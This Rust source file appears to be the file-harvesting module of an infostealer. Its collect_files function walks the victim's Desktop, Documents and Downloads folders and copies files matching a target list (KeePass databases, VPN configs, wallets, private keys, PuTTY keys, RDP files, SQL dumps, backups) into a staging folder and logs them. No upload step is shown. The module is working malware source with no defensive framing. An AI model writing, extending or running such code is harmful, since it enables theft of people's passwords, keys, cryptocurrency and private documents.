use std::fs;
use std::path::PathBuf;
use walkdir::WalkDir;

pub fn collect_files(base: &PathBuf) -> String {
    let mut out = String::new();
    let exts = [
        "txt", "pdf", "doc", "docx", "xls", "xlsx", "jpg", "jpeg",
        "png", "gif", "mp4", "zip", "rar", "kdbx", "ovpn", "wallet", "dat",
        "key", "pem", "ppk", "rdp", "sql", "bak", "conf", "cfg", "json",
    ];

    let mut dirs = vec![];
    if let Some(d) = dirs::desktop_dir() { dirs.push(d); }
    if let Some(d) = dirs::document_dir() { dirs.push(d); }
    if let Some(d) = dirs::download_dir() { dirs.push(d); }

    let out_dir = base.join("files");
    fs::create_dir_all(&out_dir).ok();

    let mut idx = 0u32;
    for root in dirs {
        for entry in WalkDir::new(&root).max_depth(3).into_iter().filter_map(|e| e.ok()) {
            if !entry.file_type().is_file() { continue; }
            let p = entry.path();
            let ext = p.extension().and_then(|e| e.to_str()).unwrap_or("").to_lowercase();
            if !exts.contains(&ext.as_str()) { continue; }
            let fname = p.file_name().unwrap().to_string_lossy().to_string();
            // уникальное имя, чтобы не перезаписывать
            let dest = out_dir.join(format!("{}_{}", idx, fname));
            if fs::copy(p, &dest).is_ok() {
                out.push_str(&format!("\n{} ({}b)", dest.display(), fs::metadata(p).map(|m| m.len()).unwrap_or(0)));
                idx += 1;
            }
        }
    }
    out
}
